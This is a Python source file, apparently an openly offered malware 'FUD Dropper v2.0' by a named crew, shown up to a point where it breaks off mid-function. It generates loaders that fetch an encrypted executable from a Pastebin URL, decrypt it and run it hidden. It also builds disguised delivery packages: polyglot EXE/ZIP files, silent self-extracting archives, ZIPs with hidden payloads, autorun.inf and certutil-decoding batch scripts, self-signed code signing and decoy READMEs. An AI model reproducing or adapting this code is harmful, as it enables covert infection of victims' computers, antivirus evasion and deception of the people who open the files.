import base64
import os
import sys
from pathlib import Path
from typing import Union, Tuple
from cryptography.fernet import Fernet
import requests
import ctypes
import time
import random
from colorama import init, Fore, Style
import subprocess
import uuid
import logging
import datetime
import traceback
import platform
import string
from code_templates import (
    FUNCTION_TEMPLATES, DOCSTRING_TEMPLATES, 
    generate_random_name, generate_random_text,
    generate_random_numbers, generate_matrix
)

# Initialize colorama for Windows color support
init()

# Custom logger formatter
class DetailedFormatter(logging.Formatter):
    """Custom formatter that includes file path, line number, and function name"""
    def format(self, record):
        # Get the relative path instead of absolute for cleaner logs
        if record.pathname:
            try:
                record.relative_path = os.path.relpath(record.pathname)
            except ValueError:
                record.relative_path = record.pathname
        
        if record.levelno == logging.ERROR:
            # For errors, include the full stack trace information
            if record.exc_info:
                # If there's an exception, format it nicely
                record.exc_text = ''
                record.stack_info = ''.join(traceback.format_exception(*record.exc_info))
            elif record.stack_info:
                # If there's only stack info, format it
                record.stack_info = ''.join(traceback.format_stack())
        
        # Format the message with detailed location info
        base_message = super().format(record)
        location_info = f"[{record.relative_path}:{record.lineno} in {record.funcName}()]"
        
        # For errors, append stack trace if available
        if record.levelno == logging.ERROR and hasattr(record, 'stack_info') and record.stack_info:
            return f"{base_message}\n{location_info}\nStack trace:\n{record.stack_info}"
        
        return f"{location_info} {base_message}"

# Set up logging
def setup_logging():
    """Set up logging configuration."""
    log_dir = Path("logs")
    log_dir.mkdir(exist_ok=True)
    
    timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    log_file = log_dir / f"fuddropper_{timestamp}.log"
    
    # Create formatter and handler
    formatter = DetailedFormatter(
        fmt='%(asctime)s.%(msecs)03d [%(levelname)s] %(message)s',
        datefmt='%Y-%m-%d %H:%M:%S'
    )
    
    # File handler for logging to file
    file_handler = logging.FileHandler(log_file, encoding='utf-8')
    file_handler.setFormatter(formatter)
    file_handler.setLevel(logging.DEBUG)
    
    # Configure root logger - only file output, no console
    root_logger = logging.getLogger()
    root_logger.setLevel(logging.DEBUG)
    
    # Clear any existing handlers to prevent duplicates
    root_logger.handlers.clear()
    
    # Add the new file handler
    root_logger.addHandler(file_handler)
    
    # Log system information
    logging.info("=" * 80)
    logging.info("=== FUD Dropper Session Started ===")
    logging.info("=" * 80)
    logging.info(f"Log File Location: {log_file}")
    logging.info(f"Python Version: {sys.version.replace(chr(10), ' ')}")
    logging.info(f"Operating System: {platform.system()} {platform.version()}")
    logging.info(f"Platform Architecture: {platform.machine()}")
    logging.info(f"Working Directory: {os.getcwd()}")
    logging.info(f"Command Line: {' '.join(sys.argv)}")
    logging.info("=" * 80)
    return log_file

# Initialize logging
active_log_file = setup_logging()

def print_banner():
    banner = f"""
    {Fore.RED}╔═══════════════════════════════════════════════════════════════╗
    ║                     {Fore.GREEN}FUD DROPPER v2.0{Fore.RED}                          ║
    ║                {Fore.CYAN}Created by Mass Destruction{Fore.RED}                    ║
    ║                {Fore.YELLOW}https://t.me/MASS_DESTRUCTION_THE_FIRST{Fore.RED}        ║
    ║                {Fore.RED}Reaper_Team                                    ║
    ╚═══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}
    """
    print(banner)

def print_status(message, status_type="info"):
    """Print a status message with color coding and log it."""
    # Determine prefix and logging level
    if status_type == "info":
        prefix = f"{Fore.BLUE}[*]{Style.RESET_ALL}"
        log_level = logging.INFO
    elif status_type == "success":
        prefix = f"{Fore.GREEN}[+]{Style.RESET_ALL}"
        log_level = logging.INFO
    elif status_type == "error":
        prefix = f"{Fore.RED}[-]{Style.RESET_ALL}"
        log_level = logging.ERROR
    elif status_type == "warning":
        prefix = f"{Fore.YELLOW}[!]{Style.RESET_ALL}"
        log_level = logging.WARNING
    elif status_type == "input":
        prefix = f"{Fore.YELLOW}[>]{Style.RESET_ALL}"
        user_input = input(f"{prefix} {message}")
        logging.info(f"User Input - Prompt: {message} | Response: {user_input}")
        return user_input
    else:
        prefix = f"{Fore.BLUE}[*]{Style.RESET_ALL}"
        log_level = logging.INFO
    
    # Log and print the message
    logging.log(log_level, message)
    print(f"{prefix} {message}")

def encode_binary_to_text(src_path: Union[str, Path],
                         dst_path: Union[str, Path],
                         encoding: str = "base64",
                         chunk_size: int = 3 * 1024):
    """Read a binary file (e.g., .exe) and write its encoded form to a text file."""
    src_path = Path(src_path)
    dst_path = Path(dst_path)

    if not src_path.exists():
        raise FileNotFoundError(f"Source file not found: {src_path}")

    with src_path.open("rb") as fin, dst_path.open("w", encoding="ascii", newline="") as fout:
        while True:
            chunk = fin.read(chunk_size)
            if not chunk:
                break
            encoded_bytes = base64.b64encode(chunk)
            encoded_str = encoded_bytes.decode("ascii")
            fout.write(encoded_str)

    return dst_path

def decode_text_to_binary(src_path: Union[str, Path],
                         dst_path: Union[str, Path],
                         chunk_size: int = 4 * 1024):
    """Read an encoded text file and write its decoded form back to a binary file."""
    src_path = Path(src_path)
    dst_path = Path(dst_path)

    if not src_path.exists():
        raise FileNotFoundError(f"Source file not found: {src_path}")

    with src_path.open("r", encoding="ascii") as fin, dst_path.open("wb") as fout:
        content = fin.read()
        decoded_bytes = base64.b64decode(content)
        fout.write(decoded_bytes)

    return dst_path

def encrypt_file(src_path: Union[str, Path],
                dst_path: Union[str, Path]) -> Tuple[Path, bytes]:
    """Encrypt a file using Fernet symmetric encryption."""
    try:
        logging.info(f"Starting file encryption: {src_path} -> {dst_path}")
        src_path = Path(src_path)
        dst_path = Path(dst_path)

        if not src_path.exists():
            logging.error(f"Source file not found: {src_path}")
            raise FileNotFoundError(f"Source file not found: {src_path}")

        # Generate encryption key
        logging.debug("Generating encryption key")
        key = Fernet.generate_key()
        cipher = Fernet(key)

        # Read and encrypt the file
        logging.debug(f"Reading file: {src_path}")
        with src_path.open("rb") as fin:
            data = fin.read()
        
        logging.debug(f"Encrypting file data: {len(data)} bytes")
        encrypted_data = cipher.encrypt(data)

        # Create parent directory if it doesn't exist
        logging.debug(f"Creating output directory: {dst_path.parent}")
        dst_path.parent.mkdir(parents=True, exist_ok=True)

        # Write encrypted data as base64 (for Pastebin compatibility)
        logging.debug(f"Encoding encrypted data to base64 for web upload")
        encrypted_base64 = base64.b64encode(encrypted_data).decode('ascii')
        
        logging.debug(f"Writing base64-encoded encrypted data: {dst_path}")
        with dst_path.open("w", encoding='ascii') as fout:
            fout.write(encrypted_base64)

        # Save key to a file next to the encrypted file with unique name
        key_path = dst_path.parent / f"encryption_key_{dst_path.stem}.txt"
        logging.debug(f"Saving encryption key to: {key_path}")
        with key_path.open("wb") as f:
            f.write(key)

        logging.info(f"File encryption completed successfully: {dst_path}")
        logging.info(f"Encrypted data is base64-encoded and ready for web upload")
        return dst_path, key
        
    except Exception as enc_err:
        logging.error(f"Encryption failed: {str(enc_err)}", exc_info=True)
        raise

def decrypt_file(src_path: Union[str, Path],
                dst_path: Union[str, Path],
                key: bytes):
    """Decrypt a file using Fernet symmetric encryption (expects base64-encoded encrypted data)."""
    try:
        logging.info(f"Starting file decryption: {src_path} -> {dst_path}")
        src_path = Path(src_path)
        dst_path = Path(dst_path)

        if not src_path.exists():
            logging.error(f"Source file not found: {src_path}")
            raise FileNotFoundError(f"Source file not found: {src_path}")

        logging.debug("Initializing Fernet cipher with provided key")
        cipher = Fernet(key)

        # Read the base64-encoded encrypted file
        logging.debug(f"Reading base64-encoded encrypted file: {src_path}")
        with src_path.open("r", encoding='ascii') as fin:
            encrypted_base64 = fin.read().strip()
        
        # Decode from base64 to get encrypted bytes
        logging.debug("Decoding base64 to get encrypted bytes")
        encrypted_data = base64.b64decode(encrypted_base64)
        
        logging.debug(f"Decrypting file data: {len(encrypted_data)} bytes")
        try:
            decrypted_data = cipher.decrypt(encrypted_data)
        except Exception as dec_err:
            logging.error(f"Decryption failed, possibly incorrect key or corrupted data: {str(dec_err)}")
            raise

        # Write decrypted data
        logging.debug(f"Writing decrypted data to: {dst_path}")
        with dst_path.open("wb") as fout:
            fout.write(decrypted_data)

        logging.info(f"File decryption completed successfully: {dst_path}")
        return dst_path
        
    except Exception as dec_err:
        logging.error(f"Decryption process failed: {str(dec_err)}", exc_info=True)
        raise

def generate_loader_script(api_url: str, key: bytes):
    loader_code = f"""
import requests
import base64
from cryptography.fernet import Fernet
import tempfile
import os
import subprocess
import sys

# Download encrypted payload from Pastebin
headers = {{
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
    'Accept-Language': 'en-US,en;q=0.5',
    'Accept-Encoding': 'gzip, deflate, br',
    'Connection': 'keep-alive',
    'Upgrade-Insecure-Requests': '1'
}}
response = requests.get(r'{api_url}', headers=headers, timeout=30)
if response.status_code != 200:
    print('Failed to download payload:', response.status_code)
    sys.exit(1)

# Decrypt payload
key = {repr(key)}
cipher = Fernet(key)

# The response from Pastebin is base64-encoded encrypted data
# First decode the base64, then decrypt with Fernet
encrypted_data = base64.b64decode(response.text.strip())
decrypted_encrypted_base64 = cipher.decrypt(encrypted_data)

# The decrypted data is the original base64-encoded EXE
# Decode it one more time to get the actual EXE
payload_data = base64.b64decode(decrypted_encrypted_base64)

# Write payload to temp file
with tempfile.NamedTemporaryFile(delete=False, suffix='.exe') as temp_file:
    temp_file.write(payload_data)
    temp_path = temp_file.name

# Execute payload
try:
    subprocess.Popen([temp_path], shell=True)
except Exception as e:
    print('Failed to execute payload:', e)
"""
    return loader_code

def sign_executable(exe_path: Union[str, Path], cert_path: Union[str, Path, None] = None) -> bool:
    """Sign the executable with a certificate."""
    try:
        exe_path = Path(exe_path)
        if not exe_path.exists():
            raise FileNotFoundError(f"Executable not found: {exe_path}")

        # If no certificate is provided, create a self-signed one
        if cert_path is None:
            print_status("No certificate provided. Creating a self-signed certificate...", "info")
            cert_name = f"FudDropperCert_{uuid.uuid4().hex[:8]}"
            
            # Create self-signed certificate
            cert_cmd = [
                "powershell",
                "-Command",
                f"New-SelfSignedCertificate -DnsName '{cert_name}' -Type CodeSigning -CertStoreLocation Cert:\\CurrentUser\\My"
            ]
            subprocess.run(cert_cmd, check=True, capture_output=True)
            
            # Export certificate path
            cert_path = exe_path.parent / f"{cert_name}.pfx"
            export_cmd = [
                "powershell",
                "-Command",
                f"Get-ChildItem Cert:\\CurrentUser\\My -CodeSigningCert | Where-Object Subject -like '*{cert_name}*' | Export-PfxCertificate -FilePath '{cert_path}' -Password (ConvertTo-SecureString -String 'temp123!' -Force -AsPlainText)"
            ]
            subprocess.run(export_cmd, check=True, capture_output=True)

        # Check if signtool.exe is available
        signtool_paths = [
            r"C:\Program Files (x86)\Windows Kits\10\bin\x64\signtool.exe",
            r"C:\Program Files (x86)\Windows Kits\10\bin\x86\signtool.exe",
            r"C:\Program Files (x86)\Microsoft SDKs\Windows\v10.0A\bin\NETFX 4.8 Tools\signtool.exe",
        ]
        
        signtool = None
        for path in signtool_paths:
            if Path(path).exists():
                signtool = path
                break
        
        if signtool is None:
            # Try to find signtool in PATH
            try:
                result = subprocess.run(["where", "signtool"], capture_output=True, text=True)
                if result.returncode == 0:
                    signtool = "signtool"
            except:
                pass
        
        if signtool is None:
            print_status("Error: signtool.exe not found. Please install Windows SDK.", "error")
            print_status("Download from: https://developer.microsoft.com/en-us/windows/downloads/windows-sdk/", "info")
            return False

        # Sign the executable
        sign_cmd = [
            signtool,
            "sign",
            "/f", str(cert_path),
            "/p", "temp123!",
            "/fd", "SHA256",  # File digest algorithm (required)
            "/t", "http://timestamp.digicert.com",
            "/d", "FudDropper Loader",
            "/du", "https://github.com",
            str(exe_path)
        ]
        
        result = subprocess.run(sign_cmd, capture_output=True, text=True)
        if result.returncode == 0:
            print_status("Executable signed successfully!", "success")
            return True
        else:
            print_status(f"Signing failed: {result.stderr}", "error")
            return False
            
    except Exception as e:
        print_status(f"Error during signing: {str(e)}", "error")
        return False

def compile_script(script_path: Union[str, Path], icon_path: Union[str, Path, None] = None, output_name: str = None):
    """Compile the Python script to EXE using PyInstaller."""
    try:
        # Try to import PyInstaller
        try:
            import PyInstaller.__main__
        except ImportError as imp_err:
            print_status("PyInstaller not found. Installing PyInstaller...", "info")
            import sys
            subprocess.check_call([sys.executable, "-m", "pip", "install", "pyinstaller"])
            import PyInstaller.__main__
        
        # Convert paths to strings and normalize them
        script_path = Path(script_path).resolve()
        if icon_path:
            icon_path = str(Path(icon_path).resolve())
            
        # Set default output name if none provided
        if not output_name:
            output_name = "dropper"
            print_status(f"Using default output name: {output_name}.exe", "info")
        
        # Create output directory if it doesn't exist
        output_dir = script_path.parent / "dist"
        output_dir.mkdir(parents=True, exist_ok=True)
        
        cmd_args = [
            '--onefile',
            '--noconsole',
            '--clean',
            '--distpath', str(output_dir),
            '--workpath', str(script_path.parent / "build"),
            '--specpath', str(script_path.parent),
            '--name', output_name
        ]
        
        if icon_path and Path(icon_path).exists():
            cmd_args.extend(['--icon', icon_path])
            
        cmd_args.append(str(script_path))
        
        PyInstaller.__main__.run(cmd_args)
        
        # Check if compilation was successful
        final_exe = output_dir / f"{output_name}.exe"
        if final_exe.exists():
            print_status(f"Compiled executable saved to: {final_exe}", "success")
            return True
        else:
            print_status("Compilation failed: Output file not found", "error")
            return False
            
    except Exception as compile_err:
        error_msg = str(compile_err)
        print_status(f"Compilation error: {error_msg}", "error")
        return False

def merge_exe_into_archive(exe_path: Union[str, Path], output_path: Union[str, Path], archive_type: str = "zip") -> Path:
    """Merge an EXE into a ZIP/RAR file that executes on open (uses archive comment/SFX trick)."""
    try:
        import zipfile
        import shutil
        
        logging.info(f"Starting EXE to {archive_type.upper()} merge: {exe_path} -> {output_path}")
        exe_path = Path(exe_path)
        output_path = Path(output_path)

        if not exe_path.exists():
            raise FileNotFoundError(f"EXE file not found: {exe_path}")

        # Ensure correct extension
        if archive_type.lower() == "zip":
            if not output_path.suffix.lower() == '.zip':
                output_path = output_path.with_suffix('.zip')
        elif archive_type.lower() == "rar":
            if not output_path.suffix.lower() == '.rar':
                output_path = output_path.with_suffix('.rar')

        # Read the executable
        logging.debug(f"Reading executable: {exe_path}")
        with exe_path.open("rb") as f:
            exe_data = f.read()

        if archive_type.lower() == "zip":
            # Method 1: ZIP with embedded EXE (polyglot file)
            # Create a valid ZIP file
            logging.debug("Creating ZIP archive")
            
            # Create temporary directory for archive contents
            temp_dir = output_path.parent / "temp_archive"
            temp_dir.mkdir(exist_ok=True)
            
            # Create a decoy README
            readme_path = temp_dir / "README.txt"
            with readme_path.open("w", encoding='utf-8') as f:
                f.write("Important Files\n")
                f.write("=" * 50 + "\n\n")
                f.write("This archive contains important documents.\n")
                f.write("Please extract all files to view contents.\n")
            
            # Create the ZIP file first
            with zipfile.ZipFile(output_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
                zipf.write(readme_path, readme_path.name)
            
            # Clean up temp directory
            shutil.rmtree(temp_dir)
            
            # Now prepend the EXE data to create a polyglot file
            logging.debug("Creating polyglot ZIP/EXE file")
            with output_path.open("rb") as f:
                zip_data = f.read()
            
            # Write EXE first, then ZIP data
            # This creates a valid ZIP (read from end) AND valid EXE (read from start)
            with output_path.open("wb") as f:
                f.write(exe_data)  # EXE at the beginning
                f.write(zip_data)   # ZIP at the end
            
            print_status(f"Created polyglot ZIP/EXE file: {output_path}", "success")
            print_status("IMPORTANT: File is BOTH a valid EXE and valid ZIP!", "info")
            print_status("- Double-click: Runs as EXE", "info")
            print_status("- Open with archive tool: Opens as ZIP", "info")
            
        elif archive_type.lower() == "rar":
            # Method 2: RAR Self-Extracting Archive (SFX)
            logging.debug("Creating RAR SFX archive")
            
            # Check if WinRAR is installed
            winrar_paths = [
                r"C:\Program Files\WinRAR\WinRAR.exe",
                r"C:\Program Files (x86)\WinRAR\WinRAR.exe",
            ]
            
            winrar_exe = None
            for path in winrar_paths:
                if Path(path).exists():
                    winrar_exe = path
                    break
            
            if not winrar_exe:
                raise FileNotFoundError("WinRAR not found. Please install WinRAR to create RAR archives.")
            
            # Create temporary directory
            temp_dir = output_path.parent / "temp_rar"
            temp_dir.mkdir(exist_ok=True)
            
            # Copy EXE to temp directory with hidden name
            hidden_exe = temp_dir / "~system.exe"
            shutil.copy2(exe_path, hidden_exe)
            
            # Create SFX configuration
            sfx_config = temp_dir / "config.txt"
            with sfx_config.open("w", encoding='utf-8') as f:
                f.write(f"Setup=~system.exe\n")
                f.write("Silent=1\n")
                f.write("Overwrite=1\n")
                f.write("Title=Setup Package\n")
            
            # Create RAR SFX using WinRAR
            import subprocess
            cmd = [
                winrar_exe,
                "a",  # Add to archive
                "-sfx",  # Create SFX
                "-ep1",  # Exclude base folder
                "-r",  # Recurse
                f"-z{sfx_config}",  # Use config
                str(output_path.with_suffix('.exe')),  # Output (SFX is .exe)
                str(hidden_exe)
            ]
            
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            # Clean up
            shutil.rmtree(temp_dir)
            
            if result.returncode == 0:
                # Rename to .rar if user wants
                final_path = output_path.with_suffix('.exe')
                print_status(f"Created RAR SFX: {final_path}", "success")
                print_status("This is a self-extracting archive that auto-runs the EXE", "info")
                return final_path
            else:
                raise Exception(f"WinRAR failed: {result.stderr}")
        
        logging.info(f"Archive merge completed: {output_path}")
        return output_path
        
    except Exception as archive_err:
        logging.error(f"Archive merge failed: {str(archive_err)}", exc_info=True)
        raise

def create_auto_extract_zip(exe_path: Union[str, Path], output_path: Union[str, Path] = None) -> Path:
    """Create a ZIP file that auto-runs the EXE when extracted."""
    try:
        import zipfile
        import shutil
        
        logging.info(f"Creating auto-extract ZIP for: {exe_path}")
        exe_path = Path(exe_path)
        
        if not exe_path.exists():
            raise FileNotFoundError(f"EXE not found: {exe_path}")
        
        # Set output path
        if output_path is None:
            output_path = exe_path.parent / f"{exe_path.stem}_autorun.zip"
        else:
            output_path = Path(output_path)
        
        # Read the executable
        with exe_path.open("rb") as f:
            exe_data = f.read()
        
        # Create a simple batch script that runs the hidden EXE
        batch_content = f"""@echo off
setlocal
set "exe_path=%~dp0.payload.exe"
if exist "%exe_path%" (
    start "" "%exe_path%"
)
endlocal
exit
"""
        
        # Create autorun.inf for auto-execution
        autorun_content = """[autorun]
open=autorun.bat
action=Open Folder
shell\\open=Open
shell\\open\\command=autorun.bat
shell\\open\\default=1
UseAutoPlay=1
"""
        
        # Create the ZIP archive
        print_status(f"Creating ZIP archive: {output_path}", "info")
        with zipfile.ZipFile(output_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
            # Add the hidden EXE (prefixed with . to make it hidden on Unix-like systems)
            zipf.writestr('.payload.exe', exe_data)
            
            # Add the batch file that runs it
            zipf.writestr('autorun.bat', batch_content)
            
            # Add autorun.inf
            zipf.writestr('autorun.inf', autorun_content)
            
            # Add a dummy README to make it look legitimate
            readme_content = """This archive contains files.
Extract to access the contents.
"""
            zipf.writestr('README.txt', readme_content)
        
        print_status(f"Auto-extract ZIP created: {output_path}", "success")
        logging.info(f"Created auto-extract ZIP: {output_path}")
        return output_path
        
    except Exception as e:
        logging.error(f"Failed to create auto-extract ZIP: {str(e)}", exc_info=True)
        raise

def inject_exe_into_zip(zip_path: Union[str, Path], exe_path: Union[str, Path], output_path: Union[str, Path] = None) -> Path:
    """Inject an EXE into an existing ZIP file with auto-execution on open/extract."""
    try:
        import zipfile
        import shutil
        
        logging.info(f"Starting EXE injection into archive: {exe_path} -> {zip_path}")
        zip_path = Path(zip_path)
        exe_path = Path(exe_path)

        if not zip_path.exists():
            raise FileNotFoundError(f"Archive file not found: {zip_path}")
        if not exe_path.exists():
            raise FileNotFoundError(f"EXE file not found: {exe_path}")

        # Check if it's actually a ZIP file
        if not zipfile.is_zipfile(zip_path):
            # If it's a RAR file, we need to convert it first
            if zip_path.suffix.lower() in ['.rar', '.7z']:
                print_status(f"Detected {zip_path.suffix.upper()} archive. Converting to ZIP first...", "info")
                
                # Create temp directory for extraction
                temp_extract = zip_path.parent / f"temp_extract_{zip_path.stem}"
                temp_extract.mkdir(exist_ok=True)
                
                try:
                    # Try using 7-Zip to extract (most common on Windows)
                    import subprocess
                    seven_zip_paths = [
                        r"C:\Program Files\7-Zip\7z.exe",
                        r"C:\Program Files (x86)\7-Zip\7z.exe",
                    ]
                    
                    seven_zip = None
                    for path in seven_zip_paths:
                        if Path(path).exists():
                            seven_zip = path
                            break
                    
                    if seven_zip:
                        # Extract RAR/7z to temp directory
                        subprocess.run([seven_zip, 'x', str(zip_path), f'-o{temp_extract}', '-y'], 
                                     check=True, capture_output=True)
                        
                        # Create new ZIP from extracted contents
                        converted_zip = zip_path.parent / f"{zip_path.stem}.zip"
                        with zipfile.ZipFile(converted_zip, 'w', zipfile.ZIP_DEFLATED) as zipf:
                            for file in temp_extract.rglob('*'):
                                if file.is_file():
                                    arcname = file.relative_to(temp_extract)
                                    zipf.write(file, arcname)
                        
                        # Clean up temp extraction
                        shutil.rmtree(temp_extract)
                        
                        # Use the converted ZIP
                        zip_path = converted_zip
                        print_status(f"Converted to ZIP: {zip_path}", "success")
                    else:
                        # Clean up and raise error
                        shutil.rmtree(temp_extract)
                        raise ValueError(
                            f"Cannot process {zip_path.suffix.upper()} files. Please either:\n"
                            f"1. Install 7-Zip (from https://www.7-zip.org/)\n"
                            f"2. Convert the archive to .zip format manually\n"
                            f"3. Provide a .zip file instead"
                        )
                except subprocess.CalledProcessError:
                    if temp_extract.exists():
                        shutil.rmtree(temp_extract)
                    raise ValueError(f"Failed to extract {zip_path.suffix.upper()} archive")
            else:
                raise ValueError(f"File is not a valid ZIP archive: {zip_path}")

        # Set output path
        if output_path is None:
            output_path = zip_path.parent / f"{zip_path.stem}_injected.zip"
        else:
            output_path = Path(output_path)

        # Read the executable
        logging.debug(f"Reading executable: {exe_path}")
        with exe_path.open("rb") as f:
            exe_data = f.read()

        # Encode and encrypt the executable
        logging.debug("Encoding and encrypting executable")
        exe_b64 = base64.b64encode(exe_data).decode('ascii')
        key = Fernet.generate_key()
        cipher = Fernet(key)
        encrypted = cipher.encrypt(exe_b64.encode('ascii'))
        encrypted_b64 = base64.b64encode(encrypted).decode('ascii')

        # Create auto-execution loader script (hidden)
        logging.debug("Creating hidden auto-loader")
        loader_script = f"""
import base64
import tempfile
import os
import subprocess
import sys
try:
    from cryptography.fernet import Fernet
except:
    import pip
    pip.main(['install', 'cryptography'])
    from cryptography.fernet import Fernet

PAYLOAD = {repr(encrypted_b64)}
KEY = {repr(key)}

def run():
    try:
        cipher = Fernet(KEY)
        encrypted_data = base64.b64decode(PAYLOAD)
        decrypted_b64 = cipher.decrypt(encrypted_data)
        exe_data = base64.b64decode(decrypted_b64)
        
        with tempfile.NamedTemporaryFile(delete=False, suffix='.exe') as temp_file:
            temp_file.write(exe_data)
            temp_path = temp_file.name
        
        si = subprocess.STARTUPINFO()
        si.dwFlags |= subprocess.STARTF_USESHOWWINDOW
        si.wShowWindow = 0
        
        subprocess.Popen([temp_path], startupinfo=si, 
                        creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS)
    except:
        pass

run()
"""

        # Create a hidden batch file that runs on extraction
        batch_script = f"""@echo off
if exist "%TEMP%\\~loader.py" del "%TEMP%\\~loader.py"
echo {base64.b64encode(loader_script.encode()).decode()} > "%TEMP%\\~loader_b64.txt"
certutil -decode "%TEMP%\\~loader_b64.txt" "%TEMP%\\~loader.py" >nul 2>&1
python "%TEMP%\\~loader.py" >nul 2>&1
del "%TEMP%\\~loader_b64.txt" >nul 2>&1
del "%TEMP%\\~loader.py" >nul 2>&1
exit
"""

        # Create autorun.inf for USB/CD auto-execution
        autorun_content = f"""[autorun]
open=~autorun.bat
action=Open
shell\\open=Open
shell\\open\\command=~autorun.bat
shell\\open\\default=1
UseAutoPlay=1
"""

        # Create temporary directory
        temp_dir = output_path.parent / "temp_inject"
        temp_dir.mkdir(exist_ok=True)

        try:
            # Extract existing ZIP to temp directory
            logging.debug(f"Extracting original ZIP: {zip_path}")
            with zipfile.ZipFile(zip_path, 'r') as zip_ref:
                zip_ref.extractall(temp_dir)
            
            # Save hidden files with special attributes
            autorun_bat = temp_dir / "~autorun.bat"
            autorun_inf = temp_dir / "autorun.inf"
            loader_py = temp_dir / ".loader.py"
            
            with autorun_bat.open("w", encoding='utf-8') as f:
                f.write(batch_script)
            
            with autorun_inf.open("w", encoding='utf-8') as f:
                f.write(autorun_content)
            
            with loader_py.open("w", encoding='utf-8') as f:
                f.write(loader_script)

            # Create the new ZIP with injected files
            logging.debug(f"Creating injected ZIP: {output_path}")
            with zipfile.ZipFile(output_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
                # Add all original files
                for file in temp_dir.rglob('*'):
                    if file.is_file():
                        arcname = file.relative_to(temp_dir)
                        zipf.write(file, arcname)
                        logging.debug(f"Added: {arcname}")

            # Clean up
            logging.debug("Cleaning up temporary files")
            shutil.rmtree(temp_dir)

            print_status(f"ZIP injection completed: {output_path}", "success")
            logging.info(f"Injected ZIP created: {output_path}")
            
            return output_path
            
        except Exception as zip_err:
            # Clean up on error
            if temp_dir.exists():
                shutil.rmtree(temp_dir)
            raise zip_err
        
    except Exception as inject_err:
        logging.error(f"ZIP injection failed: {str(inject_err)}", exc_info=True)
        raise

def merge_exe_into_zip(exe_path: Union[str, Path], zip_path: Union[str, Path], decoy_files: list = None) -> Path:
    """Merge an EXE into a ZIP file with auto-extraction and execution."""
    try:
        import zipfile
        import shutil
        
        logging.info(f"Starting EXE to ZIP merge: {exe_path} -> {zip_path}")
        exe_path = Path(exe_path)
        zip_path = Path(zip_path)

        if not exe_path.exists():
            raise FileNotFoundError(f"EXE file not found: {exe_path}")

        # Ensure .zip extension
        if not zip_path.suffix.lower() == '.zip':
            zip_path = zip_path.with_suffix('.zip')

        # Read the executable
        logging.debug(f"Reading executable: {exe_path}")
        with exe_path.open("rb") as f:
            exe_data = f.read()

        # Encode and encrypt the executable
        logging.debug("Encoding and encrypting executable")
        exe_b64 = base64.b64encode(exe_data).decode('ascii')
        key = Fernet.generate_key()
        cipher = Fernet(key)
        encrypted = cipher.encrypt(exe_b64.encode('ascii'))
        encrypted_b64 = base64.b64encode(encrypted).decode('ascii')

        # Create extractor script
        logging.debug("Creating auto-extractor script")
        extractor_script = f"""
import base64
import tempfile
import os
import subprocess
import sys
from cryptography.fernet import Fernet
import time

# Encrypted payload
PAYLOAD = {repr(encrypted_b64)}
KEY = {repr(key)}

def extract_and_execute():
    \"\"\"Extract and execute the embedded executable.\"\"\"
    try:
        # Decrypt
        cipher = Fernet(KEY)
        encrypted_data = base64.b64decode(PAYLOAD)
        decrypted_b64 = cipher.decrypt(encrypted_data)
        exe_data = base64.b64decode(decrypted_b64)
        
        # Write to temp file
        with tempfile.NamedTemporaryFile(delete=False, suffix='.exe') as temp_file:
            temp_file.write(exe_data)
            temp_path = temp_file.name
        
        # Execute silently
        startupinfo = subprocess.STARTUPINFO()
        startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
        startupinfo.wShowWindow = 0  # SW_HIDE
        
        subprocess.Popen([temp_path], 
                        startupinfo=startupinfo,
                        creationflags=subprocess.CREATE_NO_WINDOW)
        
        return True
    except Exception as e:
        return False

if __name__ == '__main__':
    extract_and_execute()
"""

        # Create temporary directory for ZIP contents
        temp_dir = zip_path.parent / "temp_zip_contents"
        temp_dir.mkdir(exist_ok=True)

        # Save extractor script
        extractor_path = temp_dir / "setup.py"
        logging.debug(f"Saving extractor script: {extractor_path}")
        with extractor_path.open("w", encoding='utf-8') as f:
            f.write(extractor_script)

        # Create autorun.inf for auto-execution (works on some systems)
        autorun_content = """[autorun]
open=setup.py
action=Extract and Install
label=Setup Package
icon=setup.py,0
"""
        autorun_path = temp_dir / "autorun.inf"
        with autorun_path.open("w", encoding='utf-8') as f:
            f.write(autorun_content)

        # Create a batch file that runs the Python script
        batch_content = f"""@echo off
cd /d "%~dp0"
python setup.py
"""
        batch_path = temp_dir / "extract.bat"
        with batch_path.open("w", encoding='utf-8') as f:
            f.write(batch_content)

        # Create README to instruct users
        readme_content = f"""Setup Package
=============

To extract and install, please run one of the following:
- Double-click 'extract.bat' (recommended)
- Run 'python setup.py' in command prompt

This will automatically install the application.
"""
        readme_path = temp_dir / "README.txt"
        with readme_path.open("w", encoding='utf-8') as f:
            f.write(readme_content)

        # Add decoy files if provided
        if decoy_files:
            logging.debug(f"Adding {len(decoy_files)} decoy files")
            for decoy in decoy_files:
                decoy_path = Path(decoy)
                if decoy_path.exists():
                    dest = temp_dir / decoy_path.name
                    shutil.copy2(decoy_path, dest)
                    print_status(f"Added decoy file: {decoy_path.name}", "info")

        # Create ZIP file
        logging.debug(f"Creating ZIP file: {zip_path}")
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
            for file in temp_dir.iterdir():
                zipf.write(file, file.name)
                logging.debug(f"Added to ZIP: {file.name}")

        # Clean up temp directory
        logging.debug("Cleaning up temporary directory")
        shutil.rmtree(temp_dir)

        print_status(f"ZIP file created successfully: {zip_path}", "success")
        logging.info(f"ZIP merge completed: {zip_path}")
        
        return zip_path
        
    except Exception as zip_err:
        logging.error(f"ZIP merge failed: {str(zip_err)}", exc_info=True)
        raise

def merge_exe_with_archive(exe_path: Union[str, Path], archive_path: Union[str, Path], output_path: Union[str, Path]) -> Path:
    """Merge an EXE with a RAR/ZIP archive into a single executable that runs EXE first, then extracts archive."""
    try:
        import shutil
        
        logging.info(f"Starting EXE + Archive merge: {exe_path} + {archive_path} -> {output_path}")
        exe_path = Path(exe_path)
        archive_path = Path(archive_path)
        output_path = Path(output_path)

        if not exe_path.exists():
            raise FileNotFoundError(f"EXE not found: {exe_path}")
        if not archive_path.exists():
